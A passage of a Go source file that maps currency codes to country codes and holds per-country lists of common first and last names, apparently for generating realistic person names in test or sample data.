	"CLP": "CL",
	"COP": "CO",
	"PEN": "PE",
	"PLN": "PL",
	"CHF": "CH",
	"SEK": "SE",
	"NOK": "NO",
	"DKK": "DK",
	"CZK": "CZ",
	"HUF": "HU",
	"RON": "RO",
	"BGN": "BG",
	"TRY": "TR",
	"UAH": "UA",
	"ILS": "IL",
	"AED": "AE",
	"SAR": "SA",
	"QAR": "QA",
	"KWD": "KW",
	"ZAR": "ZA",
	"NGN": "NG",
	"KES": "KE",
	"EGP": "EG",
	"SGD": "SG",
	"HKD": "HK",
	"TWD": "TW",
	"KRW": "KR",
	"THB": "TH",
	"PHP": "PH",
	"IDR": "ID",
	"MYR": "MY",
	"VND": "VN",
	"PKR": "PK",
	"BDT": "BD",
	"LKR": "LK",
	"JPY": "JP",
	"CNY": "CN",
	"RUB": "RU",
}

var namePools = map[string]namePool{
	"US": {
		first: []string{"James", "Mary", "Robert", "Patricia", "John", "Jennifer", "Michael", "Linda", "David", "Elizabeth", "William", "Barbara", "Richard", "Susan", "Joseph", "Jessica", "Thomas", "Sarah", "Daniel", "Karen", "Matthew", "Emily", "Anthony", "Ashley", "Andrew", "Amanda", "Joshua", "Melissa", "Christopher", "Stephanie", "Brian", "Nicole", "Kevin", "Heather"},
		last:  []string{"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez", "Wilson", "Anderson", "Taylor", "Thomas", "Moore", "Jackson", "Martin", "Lee", "Thompson", "White", "Harris", "Clark", "Lewis", "Robinson", "Walker", "Young", "Allen", "King", "Wright", "Scott", "Hill", "Green", "Adams", "Baker", "Nelson"},
	},
	"CA": {
		first: []string{"James", "Mary", "Robert", "Patricia", "John", "Jennifer", "Michael", "Linda", "David", "Elizabeth", "William", "Barbara", "Richard", "Susan", "Joseph", "Jessica", "Thomas", "Sarah", "Daniel", "Karen", "Matthew", "Emily", "Anthony", "Ashley", "Andrew", "Amanda", "Joshua", "Melissa", "Christopher", "Stephanie", "Brian", "Nicole", "Kevin", "Heather"},
		last:  []string{"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez", "Wilson", "Anderson", "Taylor", "Thomas", "Moore", "Jackson", "Martin", "Lee", "Thompson", "White", "Harris", "Clark", "Lewis", "Robinson", "Walker", "Young", "Allen", "King", "Wright", "Scott", "Hill", "Green", "Adams", "Baker", "Nelson"},
	},
	"GB": {
		first: []string{"Oliver", "George", "Harry", "Jack", "Jacob", "Noah", "Charlie", "Muhammad", "Thomas", "Oscar", "William", "James", "Henry", "Leo", "Alfie", "Joshua", "Amelia", "Olivia", "Isla", "Ava", "Mia", "Isabella", "Sophia", "Grace", "Lily", "Freya", "Emily", "Ivy", "Ella", "Rosie", "Evie", "Florence"},
		last:  []string{"Smith", "Jones", "Williams", "Taylor", "Brown", "Davies", "Wilson", "Evans", "Thomas", "Roberts", "Walker", "Wright", "Robinson", "Thompson", "White", "Hughes", "Edwards", "Green", "Hall", "Wood", "Harris", "Lewis", "Clark", "Young", "Turner", "Hill", "Cooper", "Lee", "King", "Baker"},
	},
	"IE": {
		first: []string{"Sean", "Conor", "Jack", "James", "Daniel", "Ryan", "Liam", "Noah", "Aoife", "Niamh", "Saoirse", "Emma", "Grace", "Sophie", "Hannah", "Lucy", "Caoimhe", "Meabh", "Ellie", "Ruby"},
		last:  []string{"Murphy", "Kelly", "OBrien", "Ryan", "Walsh", "Doyle", "OBrien", "Byrne", "Connor", "Dunne", "Gallagher", "Fitzgerald", "Kavanagh", "Lynch", "Mahon", "Moore", "Nolan", "Reilly", "Smith", "Sullivan"},
	},
	"DE": {
		first: []string{"Maximilian", "Alexander", "Paul", "Lukas", "Leon", "Felix", "David", "Jonas", "Jakob", "Simon", "Sophia", "Marie", "Anna", "Emma", "Hannah", "Mia", "Lena", "Lina", "Clara", "Laura", "Emilia", "Lea"},
		last:  []string{"Muller", "Schmidt", "Schneider", "Fischer", "Weber", "Meyer", "Wagner", "Becker", "Schulz", "Hoffmann", "Schaffer", "Koch", "Bauer", "Richter", "Klein", "Wolf", "Schröder", "Neumann", "Schwarz", "Zimmermann"},
	},
	"FR": {
		first: []string{"Lucas", "Louis", "Hugo", "Theo", "Leo", "Nathan", "Tom", "Adam", "Emma", "Jade", "Louise", "Alice", "Chloe", "Lea", "Manon", "Camille", "Ines", "Sarah", "Zoe", "Anna"},
		last:  []string{"Martin", "Bernard", "Dubois", "Thomas", "Robert", "Richard", "Petit", "Durand", "Leroy", "Moreau", "Simon", "Laurent", "Lefebvre", "Michel", "Garcia", "David", "Bertrand", "Roux", "Vincent", "Fournier"},
	},
	"IT": {
		first: []string{"Alessandro", "Lorenzo", "Mattia", "Francesco", "Davide", "Riccardo", "Giulia", "Sofia", "Aurora", "Giorgia", "Emma", "Greta", "Chiara", "Martina", "Alice", "Ginevra", "Beatrice", "Anna", "Vittoria"},
		last:  []string{"Rossi", "Russo", "Ferrari", "Esposito", "Bianchi", "Romano", "Colombo", "Ricci", "Marino", "Greco", "Bruno", "Gallo", "Conti", "De Luca", "Costa", "Mancini", "Rizzo", "Lombardi", "Moretti", "Barbieri"},
	},
	"ES": {
		first: []string{"Hugo", "Martin", "Daniel", "Pablo", "Mateo", "Alejandro", "Lucas", "Sofia", "Martina", "Lucia", "Maria", "Daniela", "Paula", "Valeria", "Noa", "Alba", "Carmen", "Sara", "Julia"},
		last:  []string{"Garcia", "Rodriguez", "Gonzalez", "Fernandez", "Lopez", "Martinez", "Sanchez", "Perez", "Gomez", "Martin", "Jimenez", "Ruiz", "Hernandez", "Diaz", "Moreno", "Munoz", "Alvarez", "Romero", "Molina", "Navarro"},
	},
	"PT": {
		first: []string{"Joao", "Tiago", "Rodrigo", "Diogo", "Goncalo", "Francisco", "Tomas", "Maria", "Leonor", "Margarida", "Beatriz", "Matilde", "Sofia", "Ana", "Ines", "Mariana", "Carolina", "Marta", "Catarina"},
		last:  []string{"Silva", "Santos", "Ferreira", "Pereira", "Oliveira", "Costa", "Rodrigues", "Martins", "Sousa", "Fernandes", "Gomes", "Lopes", "Marques", "Almeida", "Ribeiro", "Pinto", "Carvalho", "Teixeira", "Moreira", "Correia"},
	},
	"NL": {
		first: []string{"Daan", "Lucas", "Levi", "Sem", "Bram", "Thijs", "Sven", "Jesse", "Sofia", "Olivia", "Emma", "Zoey", "Sophie", "Eva", "Mila", "Sara", "Fenna", "Nora", "Lotte", "Saar"},
		last:  []string{"De Jong", "Jansen", "De Vries", "Van den Berg", "Van Dijk", "Bakker", "Janssen", "Visser", "Smit", "Meijer", "De Boer", "Mulder", "De Groot", "Bos", "Peters", "Hendriks", "Van Der Heijden", "Dijkstra", "Smits", "Kok"},
	},
	"BE": {
		first: []string{"Daan", "Lucas", "Liam", "Noah", "Sem", "Robbe", "Wout", "Finn", "Olivia", "Emma", "Louise", "Alice", "Marie", "Lotte", "Ella", "Sofie", "Anna", "Fien", "Nora", "Saar"},
		last:  []string{"Peeters", "Janssens", "Maes", "Jacobs", "Mertens", "Willems", "Claes", "Goossens", "Wouters", "De Smet", "De Clercq", "Vandenberghe", "Vermeulen", "Van Damme", "De Pauw", "De Vos", "Verhoeven", "Vandekerckhove", "Vandeputte"},
	},
	"AU": {
		first: []string{"Oliver", "Jack", "William", "Noah", "Leo", "Thomas", "Charlie", "Lucas", "Olivia", "Charlotte", "Amelia", "Isla", "Mia", "Ava", "Grace", "Sophia", "Harper", "Ella", "Willow", "Ruby"},
		last:  []string{"Smith", "Jones", "Williams", "Brown", "Wilson", "Taylor", "Johnson", "White", "Martin", "Anderson", "Thompson", "Nguyen", "Thomas", "Walker", "Harris", "Lee", "Robinson", "Kelly", "King", "Edwards"},
	},
	"NZ": {
		first: []string{"Oliver", "Jack", "William", "Noah", "Leo", "Thomas", "Charlie", "Olivia", "Charlotte", "Amelia", "Isla", "Mia", "Ava", "Grace", "Sophia", "Harper", "Ella", "Willow", "Ruby", "Eva"},
		last:  []string{"Smith", "Jones", "Williams", "Brown", "Wilson", "Taylor", "Johnson", "White", "Martin", "Anderson", "Thompson", "Nguyen", "Thomas", "Walker", "Harris", "Lee", "Robinson", "Kelly", "King", "Edwards"},
	},
	"BR": {
		first: []string{"Miguel", "Arthur", "Davi", "Bernardo", "Heitor", "Gabriel", "Théo", "Helena", "Alice", "Laura", "Manuela", "Valentina", "Sophia", "Beatriz", "Maria", "Cecília", "Liz", "Antonia"},
		last:  []string{"Silva", "Santos", "Oliveira", "Souza", "Rodrigues", "Ferreira", "Alves", "Pereira", "Lima", "Gomes", "Costa", "Ribeiro", "Martins", "Carvalho", "Almeida", "Lopes", "Soares", "Fernandes", "Vieira", "Barbosa"},
	},
	"MX": {
		first: []string{"Mateo", "Santiago", "Matías", "Diego", "Sebastián", "Benjamín", "Emiliano", "Mia", "Sofía", "Valentina", "Regina", "Camila", "Constanza", "Daniela", "María", "Fernanda", "Antonia", "Lucía", "Ximena", "Renata"},
		last:  []string{"García", "Rodríguez", "Martínez", "Hernández", "López", "González", "Pérez", "Sánchez", "Ramírez", "Cruz", "Flores", "Rivera", "Gómez", "Reyes", "Morales", "Torres", "Gutiérrez", "Ortiz", "Vásquez", "Mendoza"},
	},
	"AR": {
		first: []string{"Benicio", "Mateo", "Bautista", "Joaquín", "Valentín", "Thiago", "Emma", "Olivia", "Isabella", "Sofía", "Valentina", "Camila", "Lucía", "Catalina", "Renata", "Martina", "Sara", "Alma", "Antonia"},
		last:  []string{"González", "Rodríguez", "García", "Fernández", "López", "Martínez", "Pérez", "Sánchez", "Romero", "Sosa", "Álvarez", "Torres", "Ruiz", "Ramírez", "Acosta", "Castro", "Herrera", "Aguirre", "Molina", "Suárez"},
	},
	"CL": {
		first: []string{"Mateo", "Benjamín", "Vicente", "Joaquín", "Martín", "Agustín", "Santiago", "Isabella", "Sofía", "Valentina", "Antonella", "Martina", "Emma", "Lucía", "Florencia", "Renata", "Catalina", "Daniela", "Trinidad"},
		last:  []string{"González", "Muñoz", "Rojas", "Díaz", "Pérez", "Soto", "Contreras", "Silva", "Martínez", "Sepúlveda", "Figueroa", "Herrera", "Castro", "Ramírez", "Vargas", "Vásquez", "Cárdenas", "Garrido", "Espinoza", "Fuentes"},
	},
	"CO": {
		first: []string{"Mateo", "Santiago", "Diego", "Sebastián", "Emiliano", "Tomás", "Daniel", "Mariana", "Valentina", "Sara", "Valeria", "Isabella", "Gabriela", "Antonella", "Camila", "Daniela", "Lucía", "Catalina", "Sofía"},
		last:  []string{"Rodríguez", "Gómez", "González", "García", "Martínez", "López", "Hernández", "Sánchez", "Ramírez", "Torres", "Díaz", "Vargas", "Castro", "Rojas", "Moreno", "Muñoz", "Suárez", "Gutiérrez", "Ortiz", "Cardona"},
	},
	"PE": {
		first: []string{"Mateo", "Santiago", "Diego", "Sebastián", "Emiliano", "Tomás", "Daniel", "Mariana", "Valentina", "Sara", "Valeria", "Isabella", "Gabriela", "Antonella", "Camila", "Daniela", "Lucía", "Catalina", "Sofía"},
		last:  []string{"Quispe", "Flores", "Sánchez", "García", "Rodríguez", "Vargas", "Castro", "Díaz", "Romero", "Torres", "Ramos", "Cruz", "Herrera", "Mendoza", "Aguilar", "Chávez", "Ríos", "Rojas", "Cabrera", "Gutiérrez"},
	},
	"JP": {
		first: []string{"Haruto", "Sota", "Yuto", "Hinata", "Minato", "Riku", "Ren", "Koki", "Himari", "Rin", "Yui", "Mei", "Tsumugi", "Aoi", "Sakura", "Ichika", "Koharu", "Anne", "Hina", "Akari"},
		last:  []string{"Sato", "Suzuki", "Takahashi", "Tanaka", "Watanabe", "Ito", "Nakamura", "Kobayashi", "Yamamoto", "Kato", "Yoshida", "Yamada", "Sasaki", "Yamaguchi", "Matsumoto", "Inoue", "Kimura", "Hayashi", "Shimizu", "Yamazaki"},
	},
	"KR": {
		first: []string{"Minjun", "Seojun", "Doyun", "Hajun", "Siwoo", "Jiyu", "Hayoon", "Yuna", "Seoyeon", "Jiwoo", "Minseo", "Seoyun", "Hayun", "Yejin", "Siyun", "Jimin", "Chaewon", "Juheun", "Soohyun"},
		last:  []string{"Kim", "Lee", "Park", "Choi", "Jung", "Kang", "Cho", "Yoon", "Jang", "Lim", "Han", "Oh", "Seo", "Shin", "Kwon", "Hwang", "Ahn", "Song", "Yoo", "Hong"},
	},
	"CN": {
		first: []string{"Wei", "Fang", "Min", "Jing", "Lei", "Yan", "Hui", "Ying", "Li", "Hao", "Yu", "Xin", "Jie", "Qian", "Meng", "Ting", "Ling", "Chen"},
		last:  []string{"Wang", "Li", "Zhang", "Liu", "Chen", "Yang", "Huang", "Zhao", "Wu", "Zhou", "Xu", "Sun", "Ma", "Zhu", "Hu", "Guo", "He", "Lin", "Gao", "Luo"},
	},
	"HK": {
		first: []string{"Ka", "Wai", "Ho", "Man", "Wing", "Cheung", "Chi", "Chun", "Kwok", "Sze", "Mei", "Yan", "Kai", "Hin", "Lok", "Ching"},
		last:  []string{"Chan", "Wong", "Li", "Cheung", "Lau", "Chow", "Wu", "Ng", "Ho", "Choi", "Leung", "Fung", "Tang", "Mak", "Tse", "Tam"},
	},
	"TW": {
		first: []string{"Wei", "Fang", "Min", "Jing", "Lei", "Yan", "Hui", "Ying", "Li", "Hao", "Yu", "Xin", "Jie", "Qian", "Meng", "Ting", "Ling", "Chen"},
		last:  []string{"Chen", "Lin", "Wong", "Chang", "Li", "Wang", "Wu", "Liu", "Tsai", "Yang", "Huang", "Chiu", "Hsu", "Cheng", "Kuo", "Chang", "Tang", "Su"},
	},
	"SG": {
		first: []string{"Wei", "Min", "Jing", "Hao", "Yu", "Xin", "Jie", "Hui", "Yan", "Mei", "Kai", "Sze", "Kiat", "Jia", "Xuan", "Hui", "Yong", "Jun"},
		last:  []string{"Tan", "Lim", "Lee", "Ong", "Wong", "Goh", "Chua", "Chan", "Koh", "Yeo", "Ng", "Sim", "Chong", "Ho", "Fong", "Loke", "Pang", "Cheong"},
	},
	"IN": {
		first: []string{"Aarav", "Vihaan", "Aditya", "Arjun", "Sai", "Reyansh", "Ayaan", "Krishna", "Ishaan", "Ananya", "Diya", "Saanvi", "Aadhya", "Aarohi", "Anika", "Navya", "Myra", "Sara", "Zara", "Kiara"},
		last:  []string{"Sharma", "Verma", "Patel", "Gupta", "Singh", "Kumar", "Shah", "Mehta", "Joshi", "Reddy", "Nair", "Iyer", "Rao", "Desai", "Chopra", "Malhotra", "Kapoor", "Agarwal", "Bose", "Banerjee"},
	},
	"PK": {
		first: []string{"Muhammad", "Ahmed", "Ali", "Hassan", "Bilal", "Usman", "Zain", "Hamza", "Abdullah", "Ayesha", "Fatima", "Zainab", "Hooria", "Areeba", "Komal", "Laiba", "Sana", "Eman", "Maryam", "Iqra"},
		last:  []string{"Khan", "Ahmed", "Ali", "Hussain", "Malik", "Raza", "Sheikh", "Butt", "Qureshi", "Siddiqui", "Rana", "Hashmi", "Chaudhry", "Baig", "Mirza", "Awan", "Cheema", "Khokhar", "Bhatti", "Dhillon"},
	},
	"BD": {
		first: []string{"Mohammed", "Rahim", "Karim", "Hossain", "Islam", "Ahmed", "Rahman", "Tasnim", "Ayesha", "Fatema", "Sadia", "Sumaiya", "Tanjila", "Nusrat", "Mitu", "Jahan", "Akter", "Begum", "Khatun", "Parvin"},
		last:  []string{"Khan", "Ahmed", "Islam", "Rahman", "Hossain", "Begum", "Akter", "Sultana", "Sheikh", "Das", "Chakraborty", "Bose", "Dutta", "Roy", "Saha", "Mondal", "Barman", "Nath", "Talukdar", "Haque"},
	},
	"AE": {
		first: []string{"Mohammed", "Ahmed", "Ali", "Khalid", "Saeed", "Abdulla", "Rashid", "Hamdan", "Faisal", "Obaid", "Fatima", "Mariam", "Aisha", "Hind", "Shaikha", "Sara", "Reem", "Mona", "Latifa", "Noor"},
		last:  []string{"Al Marri", "Al Mansoori", "Al Hammadi", "Al Maktoum", "Al Nahyan", "Al Rashid", "Al Sharqi", "Al Zaabi", "Al Shehhi", "Al Nuaimi", "Al Hashimi", "Al Shamsi", "Al Mheiri", "Al Dhanhani", "Al Kubaisi"},
	},
	"SA": {
		first: []string{"Mohammed", "Ahmed", "Abdulaziz", "Khalid", "Saud", "Faisal", "Omar", "Abdullah", "Noura", "Sara", "Reem", "Lina", "Hessa", "Maha", "Taleen", "Aisha", "Fatima", "Maryam", "Danah", "Joud"},
		last:  []string{"Al Saud", "Al Otaibi", "Al Harbi", "Al Qahtani", "Al Ghamdi", "Al Shehri", "Al Subaie", "Maliki", "Al Zahrani", "Al Amri", "Al Dossari", "Al Anazi", "Al Rashidi", "Al Mutairi", "Al Bishi"},
	},
	"EG": {
		first: []string{"Mohamed", "Ahmed", "Mahmoud", "Ali", "Omar", "Mostafa", "Amr", "Khaled", "Hana", "Salma", "Farida", "Habiba", "Marian", "Youmna", "Jana", "Malak", "Nour", "Ziad", "Laila", "Dina"},
		last:  []string{"Mohamed", "Ahmed", "Ali", "Hassan", "Ibrahim", "Mahmoud", "Abdel", "Said", "Fathy", "Saleh", "Atef", "Sami", "Nabil", "Farouk", "Ezz", "Adel", "Wahib", "Salib", "Girgis", "Boulos"},
	},
	"MA": {
		first: []string{"Mohamed", "Youssef", "Hamza", "Omar", "Ahmed", "Mehdi", "Anas", "Imane", "Salma", "Lina", "Sara", "Ghazal", "Hiba", "Nada", "Yasmine", "Rim", "Cilia", "Maria", "Aya", "Malak"},
		last:  []string{"Alaoui", "Bennani", "Idrissi", "El Fassi", "Berrada", "Tazi", "Cherkaoui", "Belkadi", "El Amrani", "Bouazza", "Hajji", "Sebti", "Bennis", "Kabbaj", "Bouhlal", "Lahlou", "Filali", "Chraibi", "Berrady", "Squalli"},
	},
	"TR": {
		first: []string{"Yusuf", "Eymen", "Ömer", "Miraç", "Ali", "Emir", "Mustafa", "Burak", "Zeynep", "Elif", "Defne", "Azra", "Öykü", "Ecem", "Eslem", "Alara", "Zümral", "Narin", "Ela", "Selin"},
		last:  []string{"Yılmaz", "Kaya", "Demir", "Şahin", "Çelik", "Yıldız", "Yıldırım", "Öztürk", "Aydın", "Özdemir", "Arslan", "Doğan", "Kılıç", "Aslan", "Çetin", "Kara", "Koç", "Kurt", "Şimşek", "Polat"},
	},
	"GR": {
		first: []string{"Georgios", "Dimitrios", "Ioannis", "Nikolaos", "Konstantinos", "Christos", "Maria", "Eleni", "Aikaterini", "Vasiliki", "Sophia", "Anastasia", "Georgia", "Despina", "Panagiota", "Athanasia", "Paraskevi", "Ioanna"},
		last:  []string{"Papadopoulos", "Pappas", "Georgiou", "Dimitriou", "Ioannou", "Nikolaou", "Christou", "Vasileiou", "Anagnostou", "Antoniou", "Athanasiou", "Konstantinou", "Pavlou", "Iordanou", "Papanikolaou", "Oikonomou"},
	},
	"HU": {
		first: []string{"Bence", "Levente", "Máté", "Zalán", "Dániel", "Gábor", "Balázs", "Anna", "Boglárka", "Tea", "Zoé", "Lili", "Mia", "Emma", "Liza", "Viktória", "Zsófia", "Csenge", "Sára", "Réka"},
		last:  []string{"Nagy", "Kovács", "Tóth", "Szabó", "Horváth", "Varga", "Kiss", "Molnár", "Németh", "Farkas", "Balogh", "Papp", "Takács", "Juhász", "Lakatos", "Mészáros", "Simon", "Király", "Jakab", "Balázs"},
	},
	"RO": {
		first: []string{"Andrei", "David", "Matei", "Alexandru", "Alex", "Darius", "Mihai", "Andreea", "Maria", "Sofia", "Elena", "Ioana", "Alexandra", "Antonia", "Daria", "Denisa", "Gabriela", "Iulia", "Nicoleta", "Roxana"},
		last:  []string{"Popa", "Popescu", "Ionescu", "Stan", "Dumitrescu", "Marin", "Stoica", "Gheorghe", "Nicolae", "Diaconu", "Radu", "Dinu", "Ilie", "Mocanu", "Mihai", "Constantin", "Tudor", "Barbu", "Pavel", "Georgescu"},
	},
	"CZ": {
		first: []string{"Jakub", "Jan", "Tomáš", "Lukáš", "Matěj", "Ondřej", "Martin", "Vojtěch", "Eliška", "Viktorie", "Anna", "Tereza", "Sofie", "Adéla", "Emma", "Natálie", "Rozálie", "Ema", "Veronika", "Kristýna"},
		last:  []string{"Novák", "Svoboda", "Novotný", "Dvořák", "Černý", "Procházka", "Kučera", "Veselý", "Horák", "Němec", "Pokorný", "Pospíšil", "Hájek", "Králová", "Jelínek", "Štěpánek", "Kolář", "Bartoš", "Marek", "Kratochvíl"},
	},
	"PL": {
		first: []string{"Jan", "Antoni", "Jakub", "Szymon", "Aleksander", "Franciszek", "Filip", "Zuzanna", "Julia", "Zofia", "Hanna", "Maja", "Lena", "Polina", "Alicja", "Nikola", "Lidia", "Maria", "Amelia", "Wiktoria"},
		last:  []string{"Nowak", "Kowalski", "Wiśniewski", "Wójcik", "Kowalczyk", "Kamiński", "Lewandowski", "Zieliński", "Szymański", "Woźniak", "Dąbrowski", "Kozłowski", "Jankowski", "Mazur", "Krawczyk", "Kaczmarek", "Piotrowski", "Grabowski", "Nowicki", "Pawlowski"},
	},
	"SE": {
		first: []string{"William", "Liam", "Noah", "Lucas", "Elias", "Hugo", "Oliver", "Theo", "Alice", "Olivia", "Wilma", "Astrid", "Maja", "Lilly", "Elsa", "Ella", "Leah", "Ebba", "Agneta", "Freja"},
		last:  []string{"Andersson", "Johansson", "Karlsson", "Nilsson", "Eriksson", "Larsson", "Olsson", "Persson", "Svensson", "Gustafsson", "Pettersson", "Jonsson", "Jansson", "Hansson", "Bengtsson", "Jönsson", "Lindberg", "Lindström", "Lindqvist", "Lindgren"},
	},
	"NO": {
		first: []string{"Jakob", "Lucas", "Filip", "Emil", "Noah", "Olav", "Aksel", "Jonas", "Emma", "Nora", "Olivia", "Maja", "Emilie", "Sofie", "Ingrid", "Frida", "Ida", "Astrid", "Mathilde", "Selma"},
		last:  []string{"Hansen", "Johansen", "Olsen", "Larsen", "Andersen", "Nilsen", "Pedersen", "Kristiansen", "Jensen", "Karlsen", "Berg", "Haugen", "Hagen", "Johannessen", "Lie", "Haugsrud", "Lund", "Solberg", "Sandvik", "Bakken"},
	},
	"DK": {
		first: []string{"William", "Noah", "Victor", "Frederik", "Valdemar", "Otto", "Emil", "Alma", "Ellen", "Freja", "Agnes", "Clara", "Anna", "Karla", "Astrid", "Liv", "Liva", "Tilde", "Sofia", "Nora"},
		last:  []string{"Nielsen", "Hansen", "Jensen", "Pedersen", "Andersen", "Christensen", "Larsen", "Sørensen", "Rasmussen", "Jørgensen", "Petersen", "Madsen", "Kristensen", "Olsen", "Thomsen", "Christiansen", "Poulsen", "Mortensen", "Jakobsen", "Møller"},
	},
	"FI": {
		first: []string{"Eeli", "Leo", "Leevi", "Oliver", "Eero", "Daniel", "Matias", "Aleksis", "Sofia", "Lilja", "Aada", "Eeva", "Aava", "Elin", "Olivia", "Aino", "Emma", "Iines", "Ella", "Linnea"},
		last:  []string{"Korhonen", "Virtanen", "Mäkinen", "Nieminen", "Mäkelä", "Hämäläinen", "Laine", "Heikkinen", "Koskinen", "Järvinen", "Lehtinen", "Lehto", "Saarinen", "Salonen", "Rantanen", "Kallio", "Heinonen", "Laiho", "Niemi", "Tuominen"},
	},
	"AT": {
		first: []string{"Maximilian", "Paul", "Jakob", "Lukas", "Felix", "Jonas", "David", "Anna", "Marie", "Sophie", "Lena", "Emma", "Mia", "Clara", "Lina", "Valentina", "Hannah", "Lara", "Lina", "Emilia"},
		last:  []string{"Gruber", "Huber", "Bauer", "Wagner", "Pichler", "Steiner", "Mayer", "Berger", "Hofer", "Reiter", "Wieser", "Eder", "Ebner", "Leitner", "Wallner", "Wimmer", "Auer", "Eberl", "Fink", "Hauser"},
	},
	"CH": {
		first: []string{"Maximilian", "Alexander", "Paul", "Lukas", "Leon", "Felix", "David", "Sophia", "Marie", "Anna", "Emma", "Hannah", "Mia", "Lena", "Lina", "Clara", "Laura", "Emilia", "Lea", "Alina"},
		last:  []string{"Müller", "Meier", "Schmid", "Keller", "Weber", "Huber", "Brunner", "Gerber", "Steiner", "Frey", "Zimmermann", "Schmutz", "Studer", "Gfeller", "Stalder", "Buri", "Egger", "Hofer"},
	},
	"RU": {
		first: []string{"Mikhail", "Alexander", "Ivan", "Dmitri", "Nikolai", "Andrei", "Sergei", "Anastasia", "Maria", "Sofia", "Anna", "Victoria", "Daria", "Ekaterina", "Alisa", "Polina", "Varvara", "Elizaveta", "Ksenia", "Veronika"},
		last:  []string{"Ivanov", "Petrov", "Sidorov", "Smirnov", "Kuznetsov", "Popov", "Vasiliev", "Mikhailov", "Fedorov", "Volkov", "Morozov", "Novikov", "Lebedev", "Kozlov", "Sokolov", "Novikova", "Zaitsev", "Pavlov", "Semyonov", "Golubev"},
	},
	"UA": {
		first: []string{"Oleksandr", "Dmytro", "Maksym", "Andrii", "Denys", "Mykyta", "Yurii", "Sofia", "Anastasia", "Veronika", "Mariia", "Polina", "Daria", "Alina", "Kateryna", "Yulia", "Ksenia", "Viktoria", "Olena", "Iryna"},
		last:  []string{"Shevchenko", "Bondarenko", "Kovalenko", "Tkachenko", "Kovalchuk", "Kravchenko", "Oliynyk", "Boyko", "Koval", "Moroz", "Sydorenko", "Hrytsenko", "Kuzmenko", "Vasylenko", "Petrenko", "Savchenko", "Melnyk", "Rudenko", "Marchenko", "Lysenko"},
	},
	"IL": {
		first: []string{"Yosef", "Daniel", "David", "Noam", "Itai", "Ariel", "Yair", "Eitan", "Tamar", "Yael", "Noa", "Maya", "Avigayil", "Ayala", "Shira", "Talia", "Yaffa", "Adi", "Romi", "Lior"},
		last:  []string{"Cohen", "Levi", "Mizrahi", "Levin", "Friedman", "Goldman", "Rosen", "Bar", "Mor", "Vaknin", "Oved", "Sion", "Biton", "Haddad", "Malca", "Gershon", "Avraham", "Katz", "Peretz"},
	},
	"KE": {
		first: []string{"Brian", "Kevin", "Collins", "Victor", "Faith", "Mercy", "Joy", "Grace", "Kelvin", "Amos", "Calvin", "Dennis", "Blessing", "Sharon", "Esther", "Lydia", "Maureen", "Ruth", "Phelix", "Allan"},
		last:  []string{"Mwangi", "Otieno", "Kamau", "Njoroge", "Kiptoo", "Omondi", "Karanja", "Maina", "Mutua", "Wanjiku", "Achieng", "Wafula", "Kones", "Cheruiyot", "Chebet", "Owino", "Kibet", "Langat", "Njenga"},
	},
	"NG": {
		first: []string{"Tunde", "Chidi", "Emeka", "Kunle", "Bola", "Ngozi", "Chioma", "Zainab", "Aisha", "Fatima", "Oluwaseun", "Ifeoma", "Adaeze", "Chukwuemeka", "Oluwafemi", "Tobiloba", "Adebowale", "Chiamaka", "Nneka", "Yusuf"},
		last:  []string{"Okafor", "Adeyemi", "Eze", "Ibrahim", "Bello", "Olawale", "Adeleke", "Nwosu", "Ogunleye", "Abubakar", "Oyelowo", "Okeke", "Chukwu", "Adebayo", "Ojo", "Mohammed", "Sani"},
	},
	"TH": {
		first: []string{"Arthit", "Chanon", "Kornkrit", "Nattawut", "Pakorn", "Sittichai", "Pim", "Sirada", "Suchada", "Wipada", "Nattaya", "Pattama", "Pornthip", "Rattana", "Sunisa", "Yuwadee", "Anong", "Bussaba", "Kanokon"},
		last:  []string{"Saetang", "Phakdee", "Chaiyasith", "Srisutti", "Saelim", "Kittikorn", "Phakdi", "Suwannapong", "Charoenkwan", "Panyadee", "Chomchuen", "Rattanaprapha", "Suwanchai", "Phathong", "Thipsiri", "Saeng Sawang"},
	},
	"VN": {
		first: []string{"Minh", "Nam", "Hùng", "Dũng", "Hải", "Hoa", "Lan", "Mai", "Hương", "Thảo", "Linh", "Trang", "Ngọc", "Quỳnh", "Phương", "Thúy", "Duyên"},
		last:  []string{"Nguyễn", "Trần", "Lê", "Phạm", "Hoàng", "Phan", "Vũ", "Võ", "Đặng", "Bùi", "Đỗ", "Hồ", "Ngô", "Dương", "Lý", "Đinh"},
	},
	"ID": {
		first: []string{"Budi", "Andi", "Agus", "Eko", "Bambang", "Siti", "Ani", "Dewi", "Rina", "Wati", "Sri", "Putri", "Ratna", "Indah", "Sari", "Lestari", "Wulan", "Citra", "Ayuni", "Permata"},
		last:  []string{"Wijaya", "Saputra", "Pratama", "Santoso", "Wibowo", "Suryadi", "Hidayat", "Setiawan", "Nugroho", "Pranata", "Gunawan", "Halim", "Tan", "Lim", "Oei", "Go", "Hartono", "Kusuma", "Santika", "Permana"},
	},
	"PH": {
		first: []string{"Juan", "Jose", "Pedro", "Mark", "John", "Maria", "Ana", "Rosa", "Luz", "Cruz", "Angel", "Louise", "Gabriel", "Rafael", "Santiago", "Isabela", "Mariana", "Andrea", "Francesca"},
		last:  []string{"Santos", "Reyes", "Cruz", "Bautista", "Garcia", "Torres", "Lim", "Mendoza", "Castro", "Aquino", "Navarro", "Salazar", "Domingo", "Fernandez", "Villanueva", "Ramos", "Dela Cruz", "Aguilar", "Cabrera"},
	},
	"ZA": {
		first: []string{"Thabo", "Sipho", "Njabulo", "Lerato", "Thandi", "Nompumelelo", "Bongani", "Mandla", "Zanele", "Nomvula", "Sizwe", "Kagiso", "Tshepo", "Bafana", "Ayanda", "Noluthando", "Phiwe", "Zolani"},
		last:  []string{"Nkosi", "Dlamini", "Mthembu", "Mahlangu", "Zulu", "Ndlovu", "Khumalo", "Mthethwa", "Mkhize", "Cele", "Shabalala", "Zuma", "Majola", "Khoza", "Buthelezi", "Mhlongo", "Ngubane", "Majozi", "Hlongwa"},
	},
}

var defaultNamePool = namePool{
	first: []string{"James", "Mary", "Robert", "Patricia", "John", "Jennifer", "Michael", "Linda", "David", "Elizabeth", "William", "Barbara", "Richard", "Susan", "Joseph", "Jessica", "Thomas", "Sarah", "Daniel", "Karen", "Matthew", "Emily", "Anthony", "Ashley", "Andrew", "Amanda", "Joshua", "Melissa", "Christopher", "Stephanie", "Brian", "Nicole", "Kevin", "Heather"},
